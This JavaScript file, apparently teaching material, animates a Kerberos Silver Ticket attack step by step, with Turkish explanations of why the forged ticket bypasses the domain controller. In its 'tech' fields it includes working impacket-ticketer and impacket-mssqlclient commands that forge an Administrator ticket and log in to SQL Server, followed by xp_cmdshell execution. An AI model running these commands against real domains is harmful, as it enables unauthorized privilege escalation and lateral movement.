/* Silver Ticket akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc, tween } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["hesap       ", "t-m"], "svc_sql (parola: Summer2024!)"],
        [["SPN         ", "t-m"], ["MSSQLSvc/sql01.corp.local:1433", "t-a"]],
        [["NT hash     ", "t-m"], "72f0eefcc213ea8f350773b831cf2c9c"],
        [["domain SID  ", "t-m"], "S-1-5-21-1004336348-…"],
        [],
        [["hedef       ", "t-m"], "SQL01'e Administrator olarak erişim"],
      ],
    },
    {
      title: "Sahte service ticket",
      hl: [[2]],
      rows: [
        [["sname   ", "t-m"], "MSSQLSvc/sql01.corp.local:1433"],
        [["cname   ", "t-m"], ["Administrator", "t-a"]],
        [["PAC     ", "t-m"], "RID 500 · gruplar 512, 513, 519…"],
        [["şifre   ", "t-m"], "svc_sql key'iyle"],
        [],
        [["DC'ye hiçbir istek gönderilmedi.", "t-m"]],
      ],
    },
    {
      title: "AP-REQ · SQL01:1433",
      hl: [[2]],
      rows: [
        [["AP-REQ   ", "t-bold"], "Administrator → MSSQLSvc"],
        [],
        [["SQL01    ", "t-m"], "svc_sql key'iyle açılıyor mu? ", ["✓", "t-ok"]],
        [["PAC      ", "t-m"], "Administrator · Domain Admins"],
        [],
        [["PAC DC'ye doğrulatılmaz, KDC habersiz.", "t-m"]],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["SQL> ", "t-m"], "SELECT SYSTEM_USER"],
        ["CORP\\Administrator"],
        [["SQL> ", "t-m"], "SELECT IS_SRVROLEMEMBER('sysadmin')"],
        [["1", "t-ok t-bold"]],
        [["SQL> ", "t-m"], "xp_cmdshell whoami"],
        ["corp\\svc_sql"],
      ],
    },
  ];

  const ATT = { x: 150, y: 196 };
  const SQL = { x: 850, y: 196 };
  const FORGE = { x: 370, y: 196 };
  const SLOT = [{ x: 112, y: 409 }, { x: 240, y: 409 }, { x: 368, y: 409 }];

  const S = {
    att: $("n-att"), dc: $("n-dc"), fs: $("n-fs"), dcNote: $("dc-note"),
    loot: [$("loot-hash"), $("loot-sid"), $("loot-st")],
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), fsOk: $("fs-ok"),
  };
  const LOGIN = "Administrator olarak SQL01'e giriş";

  function reset() {
    [S.att, S.dc, S.fs, S.dcNote, ...S.loot, S.arcG, S.fsOk].forEach((n) => op(n, 0));
    S.fsOk.style.transform = "";
    S.arcLabel.textContent = "";
    op(S.arcLabel, 1);
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: servisin key'i elde",
      body: "svc_sql hesabının parolası daha önce Kerberoasting ile kırıldı. Bu hesap SQL01'deki MSSQL servisini çalıştırır, yani bu servise gelen ticket'lar svc_sql'in key'iyle şifrelenir. Ticket'a yazmak için {{domsid|domain SID}} de gerekir; domain'deki herhangi bir hesapla LDAP'tan okunur.",
      final() {
        op(S.att, 1); op(S.dc, 0.35); op(S.fs, 0.35);
        op(S.loot[0], 1); op(S.loot[1], 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 0.35, 500)),
          later(300, () => fade(S.fs, 0.35, 500)),
          later(500, () => fade(S.loot[0], 1, 400)),
          later(700, () => fade(S.loot[1], 1, 400)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "Ticket üretimi",
      title: "Service ticket saldırganın makinesinde üretilir",
      body: "Ticket KDC'den istenmez, saldırganın makinesinde yazılır. {{pac|PAC}}'e Administrator ve Domain Admins grubu konur, sonra ticket svc_sql'in key'iyle şifrelenir. KDC bu ticket'ı hiç görmediği için DC'de {{4769|Event ID 4769}} kaydı oluşmaz.",
      tech: "impacket-ticketer -nthash 72f0eefcc213ea8f350773b831cf2c9c -domain-sid S-1-5-21-1004336348-1177238915-682003330 -domain corp.local -spn MSSQLSvc/sql01.corp.local:1433 Administrator",
      final() {
        op(S.loot[2], 1);
        renderZoom(Z[1]);
      },
      async play() {
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 2), 180);
        const t = ticket(null);
        pos(t, FORGE.x, FORGE.y, 0.6);
        op(t, 0);
        await tween(400, (p) => { pos(t, FORGE.x, FORGE.y, 0.6 + 0.4 * p); op(t, p); });
        // PAC bilgisi ticket'a yazılır
        const pac = pill("PAC · Domain Admins");
        await flyTo(pac, ATT, { x: FORGE.x, y: FORGE.y - 46 }, 700, { lift: 40 });
        fade(r.hl[2], 1, 300);
        fade(r[2], 1, 300);
        await flyTo(pac, { x: FORGE.x, y: FORGE.y - 46 }, FORGE, 350, { lift: 0, s0: 1, s1: 0.4, o0: 1, o1: 0 });
        pac.remove();
        ring(FORGE);
        await wait(250);
        // servis key'iyle şifrelenir
        const k = keyShape("c-acc");
        await flyTo(k, SLOT[0], { x: FORGE.x + 11, y: FORGE.y }, 900, { lift: 60 });
        k.remove();
        const lock = el("use", { href: "#i-lock", x: 2, y: -10, width: 18, height: 20, class: "c-acc" }, t);
        op(lock, 0);
        await fade(lock, 1, 250);
        ring(FORGE);
        fade(r[3], 1, 300);
        await wait(350);
        await flyTo(t, FORGE, SLOT[2], 800, { s0: 1, s1: 1, lift: 40 });
        t.remove();
        op(S.loot[2], 1);
        await reveal(r.slice(4), 200);
      },
    },
    {
      short: "SQL01",
      title: "Ticket doğrudan SQL01'e sunulur",
      body: "Ticket KDC'ye uğramadan SQL01'e gönderilir. SQL01 ticket'ı kendi key'iyle açabildiği için onu KDC'nin verdiğini varsayar. Windows'ta servisler PAC'i varsayılan olarak DC'ye {{pacval|doğrulatmaz}}, bu yüzden sahte PAC fark edilmez.",
      tech: "KRB5CCNAME=Administrator.ccache impacket-mssqlclient -k -no-pass sql01.corp.local",
      final() {
        op(S.fs, 1); op(S.arcG, 1); op(S.dcNote, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[2]);
      },
      async play() {
        const r = renderZoom(Z[2], true);
        fade(S.fs, 1, 600);
        fade(S.dcNote, 1, 600);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        fade(r[0], 1, 300);
        const t = ticket("c-acc");
        await drawArc(S.arc, t);
        t.remove();
        ring(SQL);
        await wait(200);
        fade(r.hl[2], 1, 300);
        await reveal(r.slice(1), 200);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "SQL Server PAC'e bakarak bağlanan kullanıcıyı Administrator olarak görür. Bu ortamda Domain Admins SQL'de sysadmin olduğu için tam yetki gelir; değilse PAC'e sysadmin olan başka bir kullanıcı yazılır. xp_cmdshell ise komutları servisin kendi hesabıyla (svc_sql) çalıştırır.",
      final() {
        op(S.fsOk, 1);
        renderZoom(Z[3]);
      },
      async play() {
        const r = renderZoom(Z[3], true);
        ring(SQL, "ok");
        await pop(S.fsOk);
        await reveal(r.slice(0, 3), 160);
        fade(r.hl[3], 1, 300);
        await reveal(r.slice(3), 160);
      },
    },
  ];

  return { reset, steps };
});
